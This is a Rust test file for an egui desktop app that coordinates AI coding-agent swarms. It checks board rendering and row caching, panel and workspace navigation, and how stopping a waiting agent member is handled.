        .filter(|x| x.format.font_id.family == egui::FontFamily::Monospace)
        .map(|x| &job.text[x.byte_range.start.0..x.byte_range.end.0])
        .collect();
    assert_eq!(
        code,
        ["cargo test", "@backend"],
        "dentro de código, menção não realça"
    );
    // Negrito engole o `#12` (não vira referência); o `#7` aponta para as letras certas.
    assert_eq!(refs.iter().map(|(_, n)| *n).collect::<Vec<_>>(), [7]);
    let chars: Vec<char> = job.text.chars().collect();
    assert_eq!(chars[refs[0].0.clone()].iter().collect::<String>(), "#7");
    assert_eq!(
        post_job("a-b *c* -x", &p, p.ink, 400.0, COMFY.line).0.text,
        "a-b *c* -x",
        "só no começo da linha e com par"
    );
    assert_eq!(find_on_line(b"ab\ncd", 0, b"c"), None);
    assert_eq!(find_on_line(b"a**b**", 3, b"**"), Some(4));
    assert_eq!(
        (
            mark_end(b"@web x", 0),
            mark_end(b"#12 x", 0),
            mark_end(b"#x", 0),
            mark_end(b"@9", 0)
        ),
        (4, 3, 0, 0)
    );
}

#[test]
fn app_notes_in_a_row_fold_into_one_line_until_opened() {
    let ctx = headless();
    let mut entries = vec![Line::post("backend", "um", Vec::new())];
    entries.extend((0..3).map(|k| Line::note(&format!("aviso {k}"), Vec::new())));
    entries.push(Line::post("backend", "dois", Vec::new()));
    entries.push(Line::note("sozinho", Vec::new()));
    for (k, x) in entries.iter_mut().enumerate() {
        x.n = k as u64 + 1;
    }
    let key = |compact: bool, open: Vec<u64>, query: &str| RowsKey {
        swarm: "s".into(),
        query: query.into(),
        agent: None,
        pair: None,
        channel: None,
        width: 600,
        news: 0,
        compact,
        open_notes: open,
    };
    let empty_n: HashSet<String> = HashSet::new();
    ctx.run_ui(input(0.0, vec![]), |_ui| {
        let mut rows = BoardRows::default();
        rows.update(&entries, &empty_n, key(false, Vec::new(), ""));
        let folds: Vec<(u64, u32, u64)> = rows
            .rows
            .iter()
            .map(|r| (entries[r.idx as usize].n, r.fold, r.end))
            .collect();
        assert_eq!(
            folds,
            [(1, 0, 1), (2, 3, 4), (5, 0, 5), (6, 0, 6)],
            "três avisos numa linha; o sozinho fica"
        );
        assert_eq!(rows.rows[1].h, FOLD_H + COMFY.gap);
        assert!(
            (rows.total - rows.rows.iter().map(|r| r.h).sum::<f32>()).abs() < 0.01,
            "a soma acompanha a linha que encolheu"
        );
        // Pular para o aviso #3 cai na linha que o recolhe.
        assert_eq!(rows.rows.partition_point(|r| r.end < 3), 1);
        // Chegando aos poucos, dá o mesmo.
        let mut slow = BoardRows::default();
        for k in 1..=entries.len() {
            slow.update(&entries[..k], &empty_n, key(false, Vec::new(), ""));
        }
        assert_eq!(
            slow.rows
                .iter()
                .map(|r| (r.fold, r.end))
                .collect::<Vec<_>>(),
            rows.rows
                .iter()
                .map(|r| (r.fold, r.end))
                .collect::<Vec<_>>()
        );
        // Aberta, ou buscando, cada aviso tem a sua linha.
        rows.update(&entries, &empty_n, key(false, vec![2], ""));
        assert_eq!(rows.rows.len(), 6);
        rows.update(&entries, &empty_n, key(false, Vec::new(), "aviso"));
        assert_eq!(rows.rows.len(), 3);
        // Compacto: as mesmas linhas, mais baixas.
        let mut comfy = BoardRows::default();
        let mut compact = BoardRows::default();
        comfy.update(&entries, &empty_n, key(false, vec![2], ""));
        compact.update(&entries, &empty_n, key(true, vec![2], ""));
        assert_eq!(comfy.rows.len(), compact.rows.len());
        assert!(
            compact.total < comfy.total,
            "{} < {}",
            compact.total,
            comfy.total
        );
    })
    .textures_delta
    .clear();
}

#[test]
fn the_row_cache_starts_over_when_the_board_shrinks() {
    let (app, id, root) = demo("shrink", "board");
    let ctx = headless();
    let entries = app.swarm.engines[&id].entries.clone();
    let key = || RowsKey {
        swarm: id.clone(),
        query: String::new(),
        agent: None,
        pair: None,
        channel: None,
        width: 600,
        news: 0,
        compact: false,
        open_notes: Vec::new(),
    };
    let mut rows = BoardRows::default();
    let empty_n: HashSet<String> = HashSet::new();
    ctx.run_ui(input(0.0, vec![]), |_ui| {
        rows.update(&entries, &empty_n, key());
        let all = rows.rows.len();
        assert!(all > 4 && rows.done == entries.len());
        // O arquivo do quadro foi trocado por um menor: nada do que foi medido antes vale.
        let half = &entries[..entries.len() / 2];
        rows.update(half, &empty_n, key());
        assert_eq!(rows.done, half.len());
        assert_eq!(
            rows.rows.len(),
            half.iter().filter(|x| view::shown(x)).count()
        );
        assert!(rows.rows.len() < all && rows.rows.iter().all(|r| (r.idx as usize) < half.len()));
    })
    .textures_delta
    .clear();
    close(app, root);
}

#[test]
fn review_diff_file_and_changes_actions_close_the_swarm_panel() {
    let (mut app, _id, root) = demo("close-on-jump", "board");
    let sid = app.store.selected_session.unwrap();
    let pid = app.store.session(sid).unwrap().project_id;
    let proj_dir = root.join("proj");
    std::fs::create_dir_all(proj_dir.join("src")).unwrap();
    std::fs::write(proj_dir.join("src/main.rs"), "fn main() {}\n").unwrap();
    app.store.project_mut(pid).unwrap().path = proj_dir;
    app.store.session_mut(sid).unwrap().messages = vec![
        Msg::User {
            text: "edite o main".into(),
            at_ms: 1,
            model: String::new(),
        },
        Msg::Tool {
            id: "e1".into(),
            name: "Edit".into(),
            input: r#"{"file_path":"src/main.rs","old_string":"{}","new_string":"{ let _ = 1; }"}"#
                .into(),
            output: Some("ok".into()),
            is_error: false,
            started_ms: 2,
            ended_ms: 3,
        },
        Msg::Status {
            text: "Concluído".into(),
            is_error: false,
            at_ms: 4,
        },
    ];

    let ctx = headless();
    ctx.enable_accesskit();
    let mut t = 0.0;
    let mut ver_todas_bounds = None;
    let mut step = |app: &mut App, events: Vec<egui::Event>| {
        t += 0.05;
        app.drawn.workspace = false;
        let mut out = ctx.run_ui(input(t, events), |ui| app.frame(ui));
        out.textures_delta.clear();
        out.platform_output
            .accesskit_update
            .as_ref()
            .and_then(|update| {
                update
                    .nodes
                    .iter()
                    .find(|(_, node)| {
                        node.label() == Some("Ver todas")
                            && node.role() == egui::accesskit::Role::Button
                    })
                    .and_then(|(_, node)| node.bounds())
            })
    };
    let reopen_swarm = |app: &mut App,
                        step: &mut dyn FnMut(
        &mut App,
        Vec<egui::Event>,
    ) -> Option<egui::accesskit::Rect>| {
        app.swarm.ui.open = true;
        let found = step(app, Vec::new());
        assert!(app.swarm_panel_shown() && app.panel_swarm);
        found
    };

    // 1a. jump_to_review when Changes diff is not yet open.
    ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);
    assert!(app.swarm_panel_shown() && app.panel_swarm);
    app.jump_to_review(&ctx, sid, "src/main.rs", false, None);
    step(&mut app, Vec::new());
    assert!(!app.swarm.ui.open);
    assert!(!app.swarm_panel_shown());
    assert!(!app.panel_swarm);
    assert!(app.store.settings.show_workspace);
    assert_eq!(app.ws.tab, Some(WsTab::Changes));
    assert!(app.drawn.workspace);

    // 1b. jump_to_review when `already == true` (same file/staged already selected).
    reopen_swarm(&mut app, &mut step);
    app.jump_to_review(&ctx, sid, "src/main.rs", false, None);
    step(&mut app, Vec::new());
    assert!(!app.swarm.ui.open);
    assert!(!app.swarm_panel_shown());
    assert!(!app.panel_swarm);
    assert!(app.store.settings.show_workspace);
    assert_eq!(app.ws.tab, Some(WsTab::Changes));

    // 2. show_file_diff ("Ver no painel" / turn changes file click).
    reopen_swarm(&mut app, &mut step);
    app.show_file_diff(&ctx, sid, "src/main.rs");
    step(&mut app, Vec::new());
    assert!(!app.swarm.ui.open);
    assert!(!app.swarm_panel_shown());
    assert!(!app.panel_swarm);
    assert!(app.store.settings.show_workspace);
    assert_eq!(app.ws.tab, Some(WsTab::Changes));

    // 3. open_project_file (Read step "Abrir" / file link).
    reopen_swarm(&mut app, &mut step);
    app.open_project_file(&ctx, sid, "src/main.rs");
    step(&mut app, Vec::new());
    assert!(!app.swarm.ui.open);
    assert!(!app.swarm_panel_shown());
    assert!(!app.panel_swarm);
    assert!(app.store.settings.show_workspace);
    assert_eq!(app.ws.tab, Some(WsTab::Files));

    // 4. Clicking "Ver todas" in the turn changes_card (`open_changes`).
    ver_todas_bounds = reopen_swarm(&mut app, &mut step).or(ver_todas_bounds);
    ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);
    let bounds = ver_todas_bounds.expect("expected Ver todas button in transcript");
    let pos = egui::pos2(
        ((bounds.x0 + bounds.x1) * 0.5) as f32,
        ((bounds.y0 + bounds.y1) * 0.5) as f32,
    );
    for pressed in [true, false] {
        step(
            &mut app,
            vec![
                egui::Event::PointerMoved(pos),
                egui::Event::PointerButton {
                    pos,
                    button: egui::PointerButton::Primary,
                    pressed,
                    modifiers: egui::Modifiers::NONE,
                },
            ],
        );
    }
    step(&mut app, Vec::new());
    assert!(!app.swarm.ui.open);
    assert!(!app.swarm_panel_shown());
    assert!(!app.panel_swarm);
    assert!(app.store.settings.show_workspace);
    assert_eq!(app.ws.tab, Some(WsTab::Changes));

    close(app, root);
}

#[test]
fn ws_dir_stays_synced_on_jump_to_review_diff_and_open_project_file() {
    let (mut app, _id, root) = demo("ws-dir-sync", "board");
    let sid = app.store.selected_session.unwrap();
    let pid = app.store.session(sid).unwrap().project_id;
    let proj_dir = root.join("proj");
    let worktree_dir = root.join("worktree");
    std::fs::create_dir_all(proj_dir.join("src")).unwrap();
    std::fs::create_dir_all(worktree_dir.join("src")).unwrap();
    std::fs::write(proj_dir.join("src/main.rs"), "fn main() {}\n").unwrap();
    std::fs::write(worktree_dir.join("src/main.rs"), "fn main() { /* wt */ }\n").unwrap();
    app.store.project_mut(pid).unwrap().path = proj_dir.clone();

    let wt_sid = app.store.add_session(pid);
    {
        let s = app.store.session_mut(wt_sid).unwrap();
        s.cwd = Some(worktree_dir.clone());
        s.work = Some(crate::swarm::worktree::Work {
            kind: crate::swarm::roster::Workspace::Copy,
            root: worktree_dir.clone(),
            cwd: worktree_dir.clone(),
            branch: "slim/wt-sync".into(),
            base: "deadbeef".into(),
            landed: String::new(),
        });
    }

    let ctx = headless();
    let mut t = 0.0;
    let mut step = |app: &mut App| {
        t += 0.05;
        let mut out = ctx.run_ui(input(t, Vec::new()), |ui| app.frame(ui));
        out.textures_delta.clear();
    };

    // 1. Com `ws.dir == None`, `jump_to_review` mantém `ws.diff.file` e `pending_jump` após o frame seguinte.
    assert!(app.ws.dir.is_none());
    app.jump_to_review(
        &ctx,
        sid,
        "src/main.rs",
        false,
        Some(crate::app::review::ReviewLine {
            kind: crate::workspace::DiffKind::Add,
            old: None,
            new: Some(1),
            text: "fn main() {}".into(),
        }),
    );
    step(&mut app);
    assert_eq!(app.ws.dir.as_deref(), Some(proj_dir.as_path()));
    assert_eq!(app.ws.tab, Some(WsTab::Changes));
    assert_eq!(app.ws.diff.file.as_deref(), Some("src/main.rs"));
    assert!(app.review.has_pending_jump());

    // 2. Com `ws.dir == None`, `show_file_diff_mode` mantém `ws.diff.file` após o frame seguinte.
    app.ws.dir = None;
    app.ws.diff.file = None;
    app.show_file_diff_mode(&ctx, sid, "src/main.rs", false);
    step(&mut app);
    assert_eq!(app.ws.dir.as_deref(), Some(proj_dir.as_path()));
    assert_eq!(app.ws.tab, Some(WsTab::Changes));
    assert_eq!(app.ws.diff.file.as_deref(), Some("src/main.rs"));

    // 3. Trocando para uma sessão em worktree do mesmo projeto (`switching == true`),
    // `open_project_file` mantém `ws.preview.file` após o frame seguinte.
    assert_eq!(app.ws.dir.as_deref(), Some(proj_dir.as_path()));
    app.store.selected_session = Some(wt_sid);
    app.open_project_file(&ctx, wt_sid, "src/main.rs");
    step(&mut app);
    assert_eq!(app.ws.dir.as_deref(), Some(worktree_dir.as_path()));
    assert_eq!(app.ws.tab, Some(WsTab::Files));
    assert_eq!(
        app.ws.preview.file.as_deref(),
        Some(worktree_dir.join("src/main.rs").as_path())
    );

    close(app, root);
}

#[test]
fn swarm_act_stop_on_waiting_member_parks_without_leaking_halted() {
    use crate::swarm::mentions::{COORDINATOR, Mention, Via};

    let (mut app, id, root) = demo("act-stop-waiting", "board");
    let worker_sid = {
        let e = &app.swarm.engines[&id];
        e.roster
            .get("check")
            .expect("membro check de exemplo")
            .spec
            .session_id
    };

    {
        let mut e = app.swarm.engines.remove(&id).unwrap();
        Board::at(&e.dir)
            .append(crate::swarm::board::Entry::post(
                COORDINATOR,
                "@check antes do stop",
                vec![Mention {
                    to: "check".into(),
                    via: Via::Name,
                }],
            ))
            .unwrap();
        let _ = e.poll(&mut app);
        app.swarm.engines.insert(id.clone(), e);
    }
    // Garante que `check` volta ao estado de espera com uma menção anterior pendente de leitura.
    app.runs.remove(&worker_sid);
    app.asks.remove(&worker_sid);

    let (close_h, close_tx) = crate::slim::scripted_run();
    app.closing
        .insert(worker_sid, (close_h, Some(Instant::now())));
    app.waiting.insert(worker_sid, "tarefa em espera".into());

    let mut e = app.swarm.engines.remove(&id).unwrap();
    app.swarm_act(&mut e, Act::Stop(worker_sid));
    e.poll(&mut app).unwrap();
    assert!(
        !app.busy(worker_sid),
        "Act::Stop em waiting deve estacionar o membro em roster.head"
    );
    app.swarm.engines.insert(id.clone(), e);

    assert!(!app.waiting.contains_key(&worker_sid));
    assert!(!app.swarm.halted.contains(&worker_sid));

    close_tx
        .send(AgentEvent::Exited {
            code: Some(0),
            stderr_tail: String::new(),
        })
        .unwrap();
    drop(close_tx);
    let deadline = Instant::now() + Duration::from_secs(5);
    while !app.closing.is_empty() && Instant::now() < deadline {
        app.pump();
        std::thread::sleep(Duration::from_millis(2));
    }
    assert!(app.closing.is_empty());
    assert!(!app.swarm.halted.contains(&worker_sid));

    let (h, tx) = crate::slim::scripted_run();
    app.runs.insert(worker_sid, h);
    tx.send(AgentEvent::Exited {
        code: Some(1),
        stderr_tail: "boom".into(),
    })
    .unwrap();
    drop(tx);
    app.swarm.polled = None;
    let deadline = Instant::now() + Duration::from_secs(5);
    while app.runs.contains_key(&worker_sid) && Instant::now() < deadline {
        app.pump();
        std::thread::sleep(Duration::from_millis(2));
    }
    assert!(!app.runs.contains_key(&worker_sid));
    assert!(
        app.swarm.engines[&id].failure("check").is_some(),
        "próximo turno deve rodar turn_ended e registrar falha de check"
    );

    close(app, root);
}

#[test]
fn prop_r1_z5_1_review_diff_file_and_changes_actions_close_swarm_panel() {
    let ctx = headless();
    ctx.enable_accesskit();
    let time = std::cell::Cell::new(0.0_f64);
    let next_t = || {
        let v = time.get() + 0.05;
        time.set(v);
        v
    };

    crate::prop_harness::check_no_shrink(
        "prop_r1_z5_1_close_swarm_panel",
        6,
        |r| {
            let rel_file = format!("src/{}.rs", r.ident(6));
            let staged = r.bool();
            let mut ops = r.permutation(5);
            ops.push(r.usize(5));
            (rel_file, staged, ops)
        },
        |(rel_file, staged, ops)| {
            let (mut app, _id, root) = demo("prop-r1-z5-1", "board");
            let sid = app.store.selected_session.unwrap();
            let pid = app.store.session(sid).unwrap().project_id;
            let proj_dir = root.join("proj");
            std::fs::create_dir_all(proj_dir.join("src")).unwrap();
            std::fs::write(proj_dir.join(rel_file), "fn main() {}\n").unwrap();
            app.store.project_mut(pid).unwrap().path = proj_dir;
            let input_json = format!(
                r#"{{"file_path":"{}","old_string":"{{}}","new_string":"{{ let _ = 1; }}"}}"#,
                rel_file
            );
            app.store.session_mut(sid).unwrap().messages = vec![
                Msg::User {
                    text: "edite o arquivo".into(),
                    at_ms: 1,
                    model: String::new(),
                },
                Msg::Tool {
                    id: "e1".into(),
                    name: "Edit".into(),
                    input: input_json,
                    output: Some("ok".into()),
                    is_error: false,
                    started_ms: 2,
                    ended_ms: 3,
                },
                Msg::Status {
                    text: "Concluído".into(),
                    is_error: false,
                    at_ms: 4,
                },
            ];

            let mut ver_todas_bounds = None;
            let step = |app: &mut App, events: Vec<egui::Event>| {
                app.drawn.workspace = false;
                let mut out = ctx.run_ui(input(next_t(), events), |ui| app.frame(ui));
                out.textures_delta.clear();
                out.platform_output
                    .accesskit_update
                    .as_ref()
                    .and_then(|update| {
                        update
                            .nodes
                            .iter()
                            .find(|(_, node)| {
                                node.label() == Some("Ver todas")
                                    && node.role() == egui::accesskit::Role::Button
                            })
                            .and_then(|(_, node)| node.bounds())
                    })
            };

            ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);

            for &op in ops {
                app.swarm.ui.open = true;
                ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);
                if !app.swarm_panel_shown() || !app.panel_swarm {
                    close(app, root);
                    return Err("precondition failed: swarm panel did not open".into());
                }

                let expected_tab = match op {
                    0 => {
                        app.jump_to_review(&ctx, sid, rel_file, *staged, None);
                        WsTab::Changes
                    }
                    1 => {
                        app.jump_to_review(&ctx, sid, rel_file, *staged, None);
                        step(&mut app, Vec::new());
                        app.swarm.ui.open = true;
                        ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);
                        app.jump_to_review(&ctx, sid, rel_file, *staged, None);
                        WsTab::Changes
                    }
                    2 => {
                        app.show_file_diff_mode(&ctx, sid, rel_file, *staged);
                        WsTab::Changes
                    }
                    3 => {
                        app.open_project_file(&ctx, sid, rel_file);
                        WsTab::Files
                    }
                    4 => {
                        if let Some(bounds) = ver_todas_bounds {
                            let pos = egui::pos2(
                                ((bounds.x0 + bounds.x1) * 0.5) as f32,
                                ((bounds.y0 + bounds.y1) * 0.5) as f32,
                            );
                            for pressed in [true, false] {
                                step(
                                    &mut app,
                                    vec![
                                        egui::Event::PointerMoved(pos),
                                        egui::Event::PointerButton {
                                            pos,
                                            button: egui::PointerButton::Primary,
                                            pressed,
                                            modifiers: egui::Modifiers::NONE,
                                        },
                                    ],
                                );
                            }
                        } else {
                            app.open_ws_tab(Some(pid), WsTab::Changes);
                        }
                        WsTab::Changes
                    }
                    _ => unreachable!(),
                };

                ver_todas_bounds = step(&mut app, Vec::new()).or(ver_todas_bounds);
                if app.swarm.ui.open
                    || app.swarm_panel_shown()
                    || app.panel_swarm
                    || !app.store.settings.show_workspace
                    || app.ws.tab != Some(expected_tab)
                    || !app.drawn.workspace
                {
                    let diag = format!(
                        "op {op} failed: ui.open={} shown={} panel_swarm={} show_ws={} tab={:?} (exp {:?}) drawn={}",
                        app.swarm.ui.open,
                        app.swarm_panel_shown(),
                        app.panel_swarm,
                        app.store.settings.show_workspace,
                        app.ws.tab,
                        Some(expected_tab),
                        app.drawn.workspace
                    );
                    close(app, root);
                    return Err(diag);
                }
            }

            close(app, root);
            Ok(())
        },
    );
}

#[test]
fn prop_r3_z5_1_ws_dir_stays_synced_on_jump_diff_and_open_project_file() {
    let ctx = headless();
    let time = std::cell::Cell::new(0.0_f64);
    let next_t = || {
        let v = time.get() + 0.05;
        time.set(v);
        v
    };

    crate::prop_harness::check_no_shrink(
        "prop_r3_z5_1_ws_dir_sync",
        8,
        |r| {
            let rel_file = format!("src/{}.rs", r.ident(6));
            let staged = r.bool();
            let ops = r.vec_of(3, 6, |rng| (rng.bool(), rng.bool(), rng.usize(3)));
            (rel_file, staged, ops)
        },
        |(rel_file, staged, ops)| {
            let (mut app, _id, root) = demo("prop-r3-z5-1", "board");
            let main_sid = app.store.selected_session.unwrap();
            let pid = app.store.session(main_sid).unwrap().project_id;
            let proj_dir = root.join("proj");
            let wt_dir = root.join("worktree");
            std::fs::create_dir_all(proj_dir.join("src")).unwrap();
            std::fs::create_dir_all(worktree_dir_path(&wt_dir).join("src")).unwrap();
            std::fs::write(proj_dir.join(rel_file), "fn main() {}\n").unwrap();
            std::fs::write(wt_dir.join(rel_file), "fn main() { /* wt */ }\n").unwrap();
            app.store.project_mut(pid).unwrap().path = proj_dir.clone();

            let wt_sid = app.store.add_session(pid);
            {
                let s = app.store.session_mut(wt_sid).unwrap();
                s.cwd = Some(wt_dir.clone());
                s.work = Some(crate::swarm::worktree::Work {
                    kind: crate::swarm::roster::Workspace::Copy,
                    root: wt_dir.clone(),
                    cwd: wt_dir.clone(),
                    branch: "slim/prop-r3-z5-1".into(),
                    base: "deadbeef".into(),
                    landed: String::new(),
                });
            }

            let step = |app: &mut App| {
                let mut out = ctx.run_ui(input(next_t(), Vec::new()), |ui| app.frame(ui));
                out.textures_delta.clear();
            };

            for &(use_wt, reset_ws_dir, op) in ops {
                let (target_sid, expected_dir) = if use_wt {
                    (wt_sid, &wt_dir)
                } else {
                    (main_sid, &proj_dir)
                };
                app.store.selected_session = Some(target_sid);
                if reset_ws_dir {
                    app.ws.dir = None;
                    app.ws.diff.file = None;
                    app.ws.preview.file = None;
                }

                match op {
                    0 => {
                        app.jump_to_review(
                            &ctx,
                            target_sid,
                            rel_file,
                            *staged,
                            Some(crate::app::review::ReviewLine {
                                kind: crate::workspace::DiffKind::Add,
                                old: None,
                                new: Some(1),
                                text: "fn main() {}".into(),
                            }),
                        );
                        step(&mut app);
                        if app.ws.dir.as_deref() != Some(expected_dir.as_path())
                            || app.ws.tab != Some(WsTab::Changes)
                            || app.ws.diff.file.as_deref() != Some(rel_file.as_str())
                            || app.ws.diff.staged != *staged
                            || !app.review.has_pending_jump()
                        {
                            close(app, root);
                            return Err("jump_to_review state wiped on next frame".into());
                        }
                    }
                    1 => {
                        app.show_file_diff_mode(&ctx, target_sid, rel_file, *staged);
                        step(&mut app);
                        if app.ws.dir.as_deref() != Some(expected_dir.as_path())
                            || app.ws.tab != Some(WsTab::Changes)
                            || app.ws.diff.file.as_deref() != Some(rel_file.as_str())
                            || app.ws.diff.staged != *staged
                        {
                            close(app, root);
                            return Err("show_file_diff_mode state wiped on next frame".into());
                        }
                    }
                    _ => {
                        app.open_project_file(&ctx, target_sid, rel_file);
                        step(&mut app);
                        let expected_file = expected_dir.join(rel_file);
                        if app.ws.dir.as_deref() != Some(expected_dir.as_path())
                            || app.ws.tab != Some(WsTab::Files)
                            || app.ws.preview.file.as_deref() != Some(expected_file.as_path())
                        {
                            let msg = format!(
                                "open_project_file wiped preview: dir={:?} exp_dir={:?} file={:?} exp_file={:?}",
                                app.ws.dir, expected_dir, app.ws.preview.file, expected_file
                            );
                            close(app, root);
                            return Err(msg);
                        }
                    }
                }
            }

            close(app, root);
            Ok(())
        },
    );
}

fn worktree_dir_path(p: &Path) -> &Path {
    p
}

#[test]
fn prop_r4_z5_1_stopping_waiting_swarm_session_never_leaks_halted() {
    use crate::swarm::mentions::{COORDINATOR, Mention, Via};

    crate::prop_harness::check_no_shrink(
        "prop_r4_z5_1_stop_waiting_swarm",
        12,
        |r| {
            let use_swarm_act = r.bool();
            let exit_code = *r.pick(&[Some(1), Some(2), None]);
            let mention_text = format!("@check tarefa-{}", r.ident(6));
            let stderr = format!("err-{}", r.ident(6));
            (use_swarm_act, exit_code, mention_text, stderr)
        },
        |(use_swarm_act, exit_code, mention_text, stderr)| {
            let (mut app, id, root) = demo("prop-r4-z5-1", "board");
            let worker_sid = {
                let e = &app.swarm.engines[&id];
                e.roster
                    .get("check")
                    .expect("membro check de exemplo")
                    .spec
                    .session_id
            };

            {
                let mut e = app.swarm.engines.remove(&id).unwrap();
                Board::at(&e.dir)
                    .append(crate::swarm::board::Entry::post(
                        COORDINATOR,
                        mention_text,
                        vec![Mention {
                            to: "check".into(),
                            via: Via::Name,
                        }],
                    ))
                    .unwrap();
                let _ = e.poll(&mut app);
                app.swarm.engines.insert(id.clone(), e);
            }
            app.runs.remove(&worker_sid);
            app.asks.remove(&worker_sid);

            let (close_h, close_tx) = crate::slim::scripted_run();
            app.closing
                .insert(worker_sid, (close_h, Some(Instant::now())));
            app.waiting.insert(worker_sid, "tarefa em espera".into());

            if *use_swarm_act {
                let mut e = app.swarm.engines.remove(&id).unwrap();
                app.swarm_act(&mut e, Act::Stop(worker_sid));
                e.poll(&mut app).unwrap();
                app.swarm.engines.insert(id.clone(), e);
            } else {
                app.stop(worker_sid);
                let mut e = app.swarm.engines.remove(&id).unwrap();
                e.poll(&mut app).unwrap();
                app.swarm.engines.insert(id.clone(), e);
            }

            if app.waiting.contains_key(&worker_sid)
                || app.swarm.halted.contains(&worker_sid)
                || app.busy(worker_sid)
            {
                close(app, root);
                return Err("stop in waiting left waiting, leaked halted, or remained busy".into());
            }

            {
                let mut e = app.swarm.engines.remove(&id).unwrap();
                let armed = e.idle_tick(&mut app, Instant::now()).is_some();
                app.swarm.engines.insert(id.clone(), e);
                if armed {
                    close(app, root);
                    return Err("idle_tick stayed armed after stopping waiting member".into());
                }
            }

            close_tx
                .send(AgentEvent::Exited {
                    code: Some(0),
                    stderr_tail: String::new(),
                })
                .unwrap();
            drop(close_tx);
            let deadline = Instant::now() + Duration::from_secs(5);
            while !app.closing.is_empty() && Instant::now() < deadline {
                app.pump();
                std::thread::sleep(Duration::from_millis(2));
            }
            if !app.closing.is_empty() || app.swarm.halted.contains(&worker_sid) {
                close(app, root);
                return Err("closing drain failed or leaked halted".into());
            }

            let (h, tx) = crate::slim::scripted_run();
            app.runs.insert(worker_sid, h);
            tx.send(AgentEvent::Exited {
                code: *exit_code,
                stderr_tail: stderr.clone(),
            })
            .unwrap();
            drop(tx);
            app.swarm.polled = None;
            let deadline = Instant::now() + Duration::from_secs(5);
            while app.runs.contains_key(&worker_sid) && Instant::now() < deadline {
                app.pump();
                std::thread::sleep(Duration::from_millis(2));
            }
            if app.runs.contains_key(&worker_sid)
                || app.swarm.engines[&id].failure("check").is_none()
            {
                close(app, root);
                return Err("next turn did not record failure via turn_ended".into());
            }

            close(app, root);
            Ok(())
        },
    );
}

#[test]
fn board_rows_uses_lazy_measurement_and_measure_range_updates_exact_heights() {
    let ctx = headless();
    let p = theme::LIGHT;
    let mut entries = Vec::new();
    for i in 0..20u64 {
        let e = if (5..=7).contains(&i) {
            Line::note(&format!("aviso {i}"), Vec::new())
        } else {
            Line::post(
                if i % 2 == 0 { "backend" } else { "writer" },
                &"palavra longa que quebra de linha em largura estreita. "
                    .repeat((i % 4) as usize + 1),
                Vec::new(),
            )
        };
        entries.push(Line { n: i + 1, ..e });
    }
    let key = RowsKey {
        swarm: "lazy".into(),
        query: String::new(),
        agent: None,
        pair: None,
        channel: None,
        width: 320,
        news: 0,
        compact: false,
        open_notes: Vec::new(),
    };
    let empty_n: HashSet<String> = HashSet::new();
    let wrap = key.width as f32 - GUTTER_L - GUTTER_R;
    ctx.run_ui(input(0.0, vec![]), |ui| {
        let mut rows = BoardRows::default();
        rows.update(&entries, &empty_n, key.clone());
        assert_eq!(rows.done, entries.len());
        // Linhas comuns começam com measured = false; linha dobrada (fold > 0) já tem altura fixa exata.
        for r in &rows.rows {
            assert_eq!(r.measured, r.fold > 0);
        }
        rows.measure_range(
            ui.painter(),
            &entries,
            &empty_n,
            false,
            &p,
            wrap,
            COMFY,
            3,
            10,
        );
        assert!(rows.rows[3..10].iter().all(|r| r.measured));
        assert!(rows.rows[..3].iter().all(|r| !r.measured));
        assert!(rows.rows[10..].iter().all(|r| !r.measured));
        let mut expected_top = 0.0f32;
        for r in &rows.rows {
            assert!((r.top - expected_top).abs() < 1e-3);
            expected_top += r.h;
        }
        assert!((rows.total - expected_top).abs() < 1e-3);
    })
    .textures_delta
    .clear();
}

#[test]
fn lote9_board_galley_and_strip_tokens_caches_reuse_across_frames() {
    let (mut app, id, root) = demo("lote9-cache", "board");
    let ctx = headless();

    // Frame 1 populates both `post_jobs` (P10) and `strip_tokens` (P11).
    let mut out1 = ctx.run_ui(input(0.05, Vec::new()), |ui| app.frame(ui));
    out1.textures_delta.clear();
    assert!(
        !app.swarm.ui.post_jobs.entries.is_empty(),
        "board frame must populate post_jobs cache"
    );
    let first_job_ptrs: HashMap<(u64, Color32), usize> = app
        .swarm
        .ui
        .post_jobs
        .entries
        .iter()
        .map(|(&k, entry)| (k, Rc::as_ptr(entry) as usize))
        .collect();
    assert!(
        app.swarm
            .ui
            .strip_tokens
            .as_ref()
            .is_some_and(|c| c.swarm == id),
        "swarm_strip must populate strip_tokens cache"
    );
    let first_strip_at = app.swarm.ui.strip_tokens.as_ref().unwrap().at;

    // Frame 2 with unchanged state reuses the exact same Rc<LayoutJob> pointers and strip_tokens cache.
    let mut out2 = ctx.run_ui(input(0.10, Vec::new()), |ui| app.frame(ui));
    out2.textures_delta.clear();
    for (k, ptr) in &first_job_ptrs {
        let cur_ptr = app
            .swarm
            .ui
            .post_jobs
            .entries
            .get(k)
            .map(|entry| Rc::as_ptr(entry) as usize);
        assert_eq!(
            cur_ptr,
            Some(*ptr),
            "unchanged row {:?} must reuse cached LayoutJob across frames",
            k
        );
    }
    assert_eq!(
        app.swarm.ui.strip_tokens.as_ref().unwrap().at,
        first_strip_at,
        "unchanged swarm_strip must hit strip_tokens cache"
    );

    // Switching theme invalidates `post_jobs`.
    app.store.settings.theme = ThemePref::Dark;
    let mut out3 = ctx.run_ui(input(0.15, Vec::new()), |ui| app.frame(ui));
    out3.textures_delta.clear();
    assert!(
        app.swarm
            .ui
            .post_jobs
            .entries
            .iter()
            .any(|(k, entry)| first_job_ptrs.get(k) != Some(&(Rc::as_ptr(entry) as usize))),
        "theme change must invalidate post_jobs cache"
    );

    close(app, root);
}
